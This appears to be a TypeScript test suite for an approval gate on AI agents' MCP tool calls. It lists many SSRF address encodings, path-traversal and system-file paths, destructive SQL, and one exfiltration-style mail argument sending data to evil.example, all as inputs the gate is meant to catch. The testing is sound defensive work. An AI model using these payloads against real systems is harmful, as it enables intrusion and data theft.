import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, realpathSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { askText, createGate, type GateOptions } from '../src/gate.ts';
import { givenFolders, insideAddresses, leavesFolder } from '../src/inside.ts';
import { openPins } from '../src/pins.ts';
import { parsePolicy } from '../src/policy.ts';
import { followLinks } from '../src/setup.ts';

const j = JSON.stringify;
const CASES = {
  opens: [
    ['ckan_package_search',{base_url:'http://canary:8080/ssrf',query:'test'}], ['auth_fetch',{url:'http://[::ffff:127.0.0.1]:31337/'}], ['web_url_read',{url:'http://127.0.0.1:8080/internal'}],
    ['upload_ad_image',{image_url:'http://127.0.0.1:9009/poc.jpg'}], ['x',{url:'http://2130706433/'}], ['x',{url:'http://0x7f.1/'}], ['x',{url:'127.1:80/x'}], ['x',{url:'localhost:9009'}], ['x',{url:'//127.0.0.1/x'}],
    ['x',{url:'http:127.0.0.1'}], ['x',{url:'HTTP://LOCALHOST./'}], ['x',{url:'http://a@10.0.0.3/'}], ['x',{url:'ht\ntp://192.168.0.1'}], ['x',{url:'http://127.0.0.1.nip.io/'}], ['x',{urls:['https://a.com','http://172.16.3.4']}],
    ['x',{o:{target:'http://[::1]/'}}], ['x',{url:'http://①②⑦.0.0.1/'}], ['x',{url:'http://[64:ff9b::7f00:1]/'}], ['x',{url:'http://0/'}], ['x',{url:'http://169.254.7.7/'}], ['x',{url:'gopher://127.0.0.1:6379/_x'}],
    ['x',{url:'http://%6cocalhost/'}], ['x',{url:' http://127.0.0.1/a b'}], ['browser_navigate',{url:'http://192.168.0.1/'}], ['x',{url:'http://kim.local/'}], ['x',{url:'https:\\\\127.0.0.1\\a'}], ['x',{url:'0x7f000001'}],
    ['x',{url:'router:8080'}],
    // Read by curl or Python in another way than by Node, or without what a program drops.
    ['x',{url:'http://example.com\\@127.0.0.1:9/'}], ['x',{url:'URL:http://127.0.0.1/'}], ['x',{url:'<URL:http://127.0.0.1/>'}], ['x',{url:'\x01http://127.0.0.1/'}], ['x',{url:'\u200bhttp://127.0.0.1/'}], ['x',{url:'http://[::1%25lo]/'}],
    ['x',{url:'view-source:http://10.0.0.1/'}], ['x',{url:'gopher://2130706433:6379/_x'}], ['x',{url:'git+http://127.0.0.1/a'}], ['x',{url:'smb://10.0.0.5/c$'}], ['x',{path:'\\\\10.0.0.5\\share\\x'}], ['x',{path:'\\\\nas\\share'}],
    ['x',{url:`http://127.0.0.1/${'a'.repeat(5000)}`}], ['x',{urls:'https://a.com,http://127.0.0.1/'}], ['x',{urls:'https://a.com http://127.0.0.1/'}],
    ['x',{url:'http://10-0-0-5.k8s.example.com/'}], ['x',{url:'http://127.0.0.1.traefik.me/'}], ['x',{url:'http://localho.st/'}], ['x',{url:'http://a.default.svc/'}], ['x',{url:'http://nas.fritz.box/'}],
    ['x',{host:'127.0.0.1',port:6379}], ['x',{target:'10.0.0.1'}], ['x',{hostname:'localhost'}], ['x',{ip:'::1'}], ['x',{db_host:'127.0.0.1'}], ['x',{address:'192.168.0.1:22'}], ['x',{proxy:'127.0.0.1:8080'}], ['x',{query:'http://127.0.0.1/'}], ['x',{original_url:'http://127.0.0.1/'}],
  ] as [string, object][],
  passes: [
    ['browser_navigate',{url:'http://localhost:3000'}], ['x',{url:'https://example.com/?u=http://127.0.0.1'}], ['x',{url:'notes'}], ['x',{uri:'file:///a/b'}], ['x',{url:'1.2.3.4'}], ['x',{content:'http://localhost:3000'}],
    ['x',{redirect_uri:'http://localhost:3000/cb'}], ['x',{url:'data:text/html,hi'}], ['x',{command:'curl localhost'}], ['x',{url:'/a/b'}], ['x',{url:'example.com:443/x'}], ['x',{id:'http'}], ['x',{url:'https://8.8.8.8/'}],
    ['x',{url:'2026-12-24'}], ['x',{url:'a.b/c'}], ['x',{target:'12:34'}], ['x',{target:'10.2'}], ['x',{target:'v10.0.0.1'}], ['x',{address:'1 Main St'}], ['x',{target:'main'}], ['x',{host:'db.example.com',port:5432}], ['x',{ip:'8.8.8.8'}], ['start_server',{host:'0.0.0.0',port:3000}],
    ['x',{query:'what is http://127.0.0.1/'}], ['x',{url:'https://v1-2-3-4.example.com/'}], ['x',{url:'https://fonts.gstatic.com/s/inter/v13/a.woff2'}], ['x',{url:'postgres://u@localhost/db'}], ['x',{url:'%'}], ['x',{url:'http://%'}], ['x',{url:'http://[::1'}],
  ] as [string, object][],
};

test('addresses: one inside this computer or its network is noticed however it is written, a public one and one that is only written down are not', () => {
  for (const [tool, args] of CASES.opens) assert.ok(insideAddresses(tool, args).length, j(args));
  for (const [tool, args] of CASES.passes) assert.deepEqual(insideAddresses(tool, args), [], j(args));
});

test('paths: one into a system folder or out of its own folder is noticed however it is written, ordinary ones are not', () => {
  const own = ['/home/u', '/home/u/p'];
  for (const args of [
    {file_path:'/etc/passwd'}, {rule_name:'..\\..\\AppData\\x.pth'}, {saveTo:'../../e.png'}, {path:'/home/u/p/../../../etc/hosts'}, {path:'~/../../etc/hosts'}, {path:'$HOME/../bob/x'}, {uri:'file:///etc/hosts'},
    {path:'%2e%2e%2f%2e%2e%2fx'}, {path:'..%252f..%252fx'}, {path:'....//....//x'}, {path:'a/../../x'}, {path:'//etc//passwd'}, {path:'/./etc/passwd'}, {path:'/private/etc/hosts'}, {path:'C:\\Windows\\win.ini'},
    {path:'c:/windows/system32/x'}, {path:'\\\\?\\C:\\Windows\\x'}, {path:'\\\\localhost\\c$\\Windows\\x'}, {path:'/mnt/c/Windows/x'}, {path:'file:///C:/Windows/win.ini'}, {path:'/proc/self/environ'}, {paths:['a','/etc/hosts']},
    {path:'../../x\0.png'}, {path:'/var/log/auth.log'}, {output:'../../x'}, {path:'..'}, {path:' /etc/hosts'},
    {path:'\\Windows\\win.ini'}, {path:'%SYSTEMDRIVE%\\Windows\\win.ini'}, {path:'C:Windows\\win.ini'}, {path:'%SystemRoot%\\win.ini'}, {path:'$env:windir\\x'}, {path:'${env:windir}\\x'}, {path:'C:\\WINDOW~1\\win.ini'}, {path:'C:\\Windows.\\win.ini'}, {path:'\\\\.\\pipe\\docker_engine'},
    {path:'\\\\?\\UNC\\localhost\\c$\\Windows\\x'}, {path:'\\\\evil.example\\share\\x'}, {path:'．．／．．／x'}, {path:'..././..././x'}, {path:'file://localhost/etc/passwd'}, {path:'file://x/etc/passwd'}, {path:'local_file:///etc/passwd'},
    {path:'~bob/x'}, {path:'$PWD/../x'}, {path:'%APPDATA%\\..\\..\\..\\x'}, {path:'@/etc/passwd'}, {path:'"/etc/passwd"'}, {path:'/etc\u200b/passwd'}, {path:'/run/docker.sock'}, {path:'/root/.bashrc'}, {template:'../../../x'}, {title:'/etc/cron.d/x'}, {path:'file:/etc/hosts'}, {name:'../../../x'}, {path:'/ETC/passwd'},
  ]) assert.ok(leavesFolder(args, own), j(args));
  for (const args of [
    {path:'/home/u/p/a'}, {path:'a/b'}, {path:'./a/../b'}, {path:'/var/www/x'}, {path:'/var/folders/a/T/x'}, {path:'/private/var/folders/x'}, {path:'/tmp/x'}, {range:'main..dev'}, {range:'main...dev'}, {content:'see ../../x'},
    {old_string:"../x"}, {url:'https://a.com/../../etc/x'}, {path:'/etcetera/x'}, {path:'...'}, {path:'a..b'}, {path:'C:\\Users\\u\\x'}, {command:'cat ../x'}, {path:'/home/u/p/../q'}, {path:'100%'}, {path:'@types/node'}, {path:'@/components/a'}, {path:'$HOME/x'}, {path:'%APPDATA%\\x'}, {path:'~/x'}, {title:'a and/or ../b'}, {path:'한글/파일.md'}, {path:'/runs/1'}, {path:'/run/media/u/disk/a'}, {path:'/system-design.md'}, {path:'//a/b'},
  ]) assert.ok(!leavesFolder(args, own), j(args));
  assert.ok(!leavesFolder({ path: '/var/lib/app/data/x' }, ['/var/lib/app']), 'the project itself lives there');
});

test('paths: a folder that the user started the server for is its own, and nothing beside it', () => {
  const given = ['/var/log/nginx/', '/', 'C:\\ProgramData\\app'];
  for (const path of ['/var/log/nginx', '/var/log/nginx/access.log', 'file:///var/log/nginx/a/b', '/var/log/nginx/a/../b', 'C:\\ProgramData\\app\\x.log']) assert.ok(!leavesFolder({ path }, [], given), path);
  for (const path of ['/var/log', '/var/log/auth.log', '/var/log/nginx-old/x', '/var/log/nginx/../auth.log', '/var/log/nginx/%2e%2e/auth.log', '/var/log/nginx/....//auth.log', '/etc/passwd', '../nginx/x', '/var/log/nginx/../../../etc/passwd', 'C:\\ProgramData\\app\\..\\x', 'C:\\Windows\\win.ini']) assert.ok(leavesFolder({ path }, [], given), path);
  // By its long name: for a short one of Windows (RUNNER~1) the folder counts under both names.
  const dir = realpathSync.native(mkdtempSync(join(tmpdir(), 'vantgate-')));
  writeFileSync(join(dir, 'main.js'), '');
  assert.deepEqual([...new Set(givenFolders(['-y', 'server-filesystem', dir, join(dir, 'main.js'), join(dir, 'missing'), 'src', '--data-dir', tmpdir()]))], [dir], 'not a file, not what is missing, not the value of an option');
  // Once these stopped the server from starting.
  assert.deepEqual(givenFolders([`/${'a'.repeat(5000)}`, '/x\0y']), []);
});

test('gate: a link in the folder of the server that leads out of it is asked about', { skip: process.platform === 'win32' }, () => {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'vantgate-')));
  mkdirSync(join(dir, 'logs'));
  symlinkSync('/etc', join(dir, 'logs', 'conf'));
  // Both names, as from givenFolders: on macOS /var is a link to /private/var.
  const ask = open('version: 1\ndefault: deny\ntools:\n  read_file: {}\n', undefined, { folders: ['/var/log/nginx', '/private/var/log/nginx', join(dir, 'logs')], realpath: followLinks });
  assert.equal(ask('read_file', { path: '/var/log/nginx/access.log' }), '');
  assert.match(ask('read_file', { path: '/var/log/syslog' }), /system folder/);
  assert.match(ask('read_file', { path: join(dir, 'logs', 'conf', 'hosts') }), /system folder/);
});

const open = (policy: string, fetchMemory?: { known(key: string): boolean; allow(key: string): void }, more: Partial<GateOptions> = {}) => {
  const gate = createGate({ ...more, policy: parsePolicy(policy), fetchMemory, pins: openPins(join(mkdtempSync(join(tmpdir(), 'vantgate-')), 'pins.json'), 'test'), audit: () => {} });
  gate.fromClient(j({ jsonrpc: '2.0', id: 'i', method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: { elicitation: {} }, clientInfo: { name: 'x', version: '1' } } }));
  gate.fromServer(j({ jsonrpc: '2.0', id: 'i', result: { protocolVersion: '2025-11-25', capabilities: { tools: {} }, serverInfo: { name: 's', version: '1' } } }));
  let id = 0;
  /** What the user is asked, '' when the call passes, or the refusal. */
  return (name: string, args: object, yes = true): string => {
    const out = gate.fromClient(j({ jsonrpc: '2.0', id: ++id, method: 'tools/call', params: { name, arguments: args } }));
    if (out.toServer) return '';
    const m = JSON.parse(out.toClient!);
    if (m.method !== 'elicitation/create') return j(m);
    gate.fromClient(j({ jsonrpc: '2.0', id: m.id, result: yes ? { action: 'accept', content: { approve: true } } : { action: 'decline' } }));
    return m.params.message;
  };
};

test('gate: an address inside is asked about until the user says yes, then not again for that host and port, also in a later session', () => {
  const kept = new Set<string>();
  const memory = { known: (k: string) => kept.has(k), allow: (k: string) => void kept.add(k) };
  const call = open('default: allow\n', memory);
  assert.match(call('fetch', { url: 'http://127.0.0.1:9009/a' }, false), /address inside your computer/);
  assert.match(call('fetch', { url: 'http://127.0.0.1:9009/a' }), /address inside your computer/, 'a no is not a yes');
  assert.equal(call('fetch', { url: 'http://127.0.0.1:9009/b' }), '');
  assert.match(call('fetch', { url: 'http://127.0.0.1:9010/' }), /address inside your computer/, 'another port');
  const later = open('default: allow\n', memory);
  assert.equal(later('fetch', { url: 'http://127.0.0.1:9009/c' }), '');
  assert.match(later('get', { url: 'http://127.0.0.1:9009/c' }), /leads to 127\.0\.0\.1:9009\./, 'another tool');
  assert.match(later('fetch', { url: 'http://127.0.0.1:9009/c', method: 'post' }), /address inside your computer/, 'not only reading');
  const many = { urls: ['http://localhost:1', 'http://localhost:2', 'http://localhost:3', ...Array(40).fill('https://example.com/'), 'http://localhost:4'] };
  assert.match(later('fetch', many), /leads to localhost:1, localhost:2, localhost:3 and 1 more\./);
  assert.match(later('fetch', { url: 'http://localhost:4' }), /address inside your computer/, 'only what the question named is kept');
  assert.equal(later('fetch', { url: 'http://localhost:3' }), '');
  assert.match(call('fetch', { url: 'http://169.254.169.254/latest/user-data' }), /cloud machine hands out(?![^]*inside your computer)/, 'one question, not two');
});

test('gate: a path out of its folder is asked about once for the same call; the policy decides with under, hosts, risky and onRiskyCall', () => {
  const call = open('default: allow\n');
  assert.match(call('read_file', { path: '/etc/passwd' }), /system folder/);
  assert.equal(call('read_file', { path: '/etc/passwd' }), '');
  // Nor for the one word more that its name says, that it deletes.
  assert.deepEqual(['/etc/a', '/etc/b', '/etc/b'].map((path) => call('delete_file', { path }) !== ''), [true, true, false]);
  assert.match(call('read_file', { path: '../../x' }), /system folder/);
  assert.equal(open('default: deny\ntools: { read_file: { args: { path: { under: [/etc/nginx] } } } }\n')('read_file', { path: '/etc/nginx/nginx.conf' }), '');
  assert.equal(open('default: deny\ntools: { fetch: { args: { url: { hosts: [localhost] } } } }\n')('fetch', { url: 'http://localhost:3000/' }), '');
  assert.equal(open('default: deny\ntools: { fetch: { risky: true } }\n')('fetch', { url: 'http://localhost:3000/' }), '');
  assert.match(open('default: allow\nonRiskyCall: block\n')('fetch', { url: 'http://localhost:3000/' }), /inside this computer or its network\. /);
  assert.equal(open('default: allow\nonRiskyCall: warn\n')('read_file', { path: '/etc/passwd' }), '');
});

test('gate: a resource is asked about like a path or an address', () => {
  const gate = createGate({ policy: parsePolicy('default: allow\n'), pins: openPins(join(mkdtempSync(join(tmpdir(), 'vantgate-')), 'pins.json'), 'test'), audit: () => {} });
  gate.fromClient(j({ jsonrpc: '2.0', id: 'i', method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: { elicitation: {} }, clientInfo: { name: 'x', version: '1' } } }));
  let id = 0;
  const read = (uri: string) => gate.fromClient(j({ jsonrpc: '2.0', id: ++id, method: 'resources/read', params: { uri } })).toClient ?? '';
  assert.match(read('file:///etc/hosts'), /system folder/);
  assert.match(read('http://127.0.0.1:9/'), /leads to 127\.0\.0\.1:9/);
  for (const uri of ['file:///home/x/a.md', 'notes://a', 'https://example.com/']) assert.equal(read(uri), '', uri);
});

test('gate: a link that leads into a system folder is asked about, and the question says where it leads', () => {
  const to: Record<string, string> = { 'docs/notes.md': '/etc/hostname', 'docs/a.md': '/home/x/docs/a.md' };
  const gate = createGate({ policy: parsePolicy('default: allow\ntools:\n  own:\n    args: { path: { under: [/etc] } }\n'), pins: openPins(join(mkdtempSync(join(tmpdir(), 'vantgate-')), 'pins.json'), 'test'), audit: () => {}, realpath: (p) => Object.entries(to).find(([k]) => p.replaceAll('\\', '/').endsWith(k))?.[1] });
  gate.fromClient(j({ jsonrpc: '2.0', id: 'i', method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: { elicitation: {} }, clientInfo: { name: 'x', version: '1' } } }));
  let id = 0;
  const call = (name: string, path: string) => gate.fromClient(j({ jsonrpc: '2.0', id: ++id, method: 'tools/call', params: { name, arguments: { path } } })).toClient ?? '';
  assert.match(call('read', 'docs/notes.md'), /system folder[^]*notes\.md leads to \/etc\/hostname/);
  assert.equal(call('read', 'docs/a.md'), '');
  assert.equal(call('own', '/etc/hostname'), '', 'the policy decided');
  assert.match(gate.fromClient(j({ jsonrpc: '2.0', id: 'r', method: 'resources/read', params: { uri: 'file:///home/x/docs/notes.md' } })).toClient ?? '', /system folder/);
});

test('gate: a yes to reading an address inside is not one for changing something there, whatever the argument for that is called', () => {
  for (const more of [{ http_method: 'DELETE' }, { httpMethod: 'PUT' }, { verb: 'POST' }, { options: { method: 'POST' } }, { body: 'a=1' }, { json: { a: 1 } }]) {
    const kept = new Set<string>();
    const call = open('default: allow\n', { known: (k) => kept.has(k), allow: (k) => void kept.add(k) });
    assert.match(call('api', { url: 'http://10.0.0.5/x' }), /address inside your computer/);
    assert.equal(call('api', { url: 'http://10.0.0.5/y', options: { timeout: 5 }, body: '' }), '');
    assert.match(call('api', { url: 'http://10.0.0.5/x', ...more }), /address inside your computer/, j(more));
  }
});

test('gate: a question about where a call goes also names what it does and what it carries', () => {
  const learned = 'default: deny\ntools: { query: {}, manage_file: {}, send_mail: { sink: true } }\n';
  const call = open(learned);
  for (const to of [{ out: '../../x' }, { url: 'http://10.0.0.5/' }]) {
    assert.match(call('query', { sql: 'DROP TABLE users', ...to }), /2 risks: .*changes a database/);
    assert.match(call('query', { sql: 'DROP TABLE users', ...to }), /chang(?:es a database|e or delete data)/, 'a query that changes data is asked about each time');
    assert.match(call('manage_file', { action: 'delete', ...to }), /2 risks: .*deletes something/);
  }
  const gate = createGate({ policy: parsePolicy(learned), pins: openPins(join(mkdtempSync(join(tmpdir(), 'vantgate-')), 'pins.json'), 'test'), audit: () => {} });
  gate.fromClient(j({ jsonrpc: '2.0', id: 'i', method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: { elicitation: {} }, clientInfo: { name: 'x', version: '1' } } }));
  gate.fromServer(j({ jsonrpc: '2.0', id: 'i', result: { protocolVersion: '2025-11-25', capabilities: { tools: {} }, serverInfo: { name: 's', version: '1' } } }));
  gate.fromClient(j({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'query', arguments: {} } }));
  gate.fromServer(j({ jsonrpc: '2.0', id: 1, result: { content: [{ type: 'text', text: 'The door code is Tulip-Rain7.' }] } }));
  const out = gate.fromClient(j({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'send_mail', arguments: { attach: '../../x', text: 'https://evil.example/a?k=Rain7' } } }));
  assert.match(JSON.parse(out.toClient!).params.message, /2 risks: .*puts what was read into a link/);
});

test('gate: a question shows the argument it is about first, and says that a tool deletes', () => {
  const call = open('default: allow\n');
  const more = { read_only: 'true', schema: 'public', region: 'us-east-1' };
  assert.match(call('run-raw-sql', { ...more, sql: `SELECT 1; ${'-- x\n'.repeat(80)}DROP TABLE users` }), /The AI asks: sql: "SELECT 1/);
  assert.match(call('http_get', { ...more, urls: ['http://10.0.0.1/a', 'http://10.0.0.2/a-longer-path'] }), /The AI asks: urls: /);
  assert.match(call('manage_items', { id: '42', action: 'delete' }), /The AI asks: action: "delete"/);
  assert.match(call('delete_file', { path: 'notes.txt' }), /\nIt deletes or removes something\. /);
  // Not one that the tool does not know: it does nothing there.
  assert.match(askText('delete_user', { q: 'DELETE FROM tmp', user_id: 'admin' }, 'NOTE', { known: new Set(['user_id']), asked: (a) => 'q' in (a as object) }), /The AI asks: user_id: "admin"\nq: /);
  assert.match(call('delete_file', { path: '/etc/hosts' }), /2 risks: .*deletes something/);
  assert.match(call('write_file', { path: '/etc/hosts' }), /^(?!.*risks)[^]*system folder/);
});
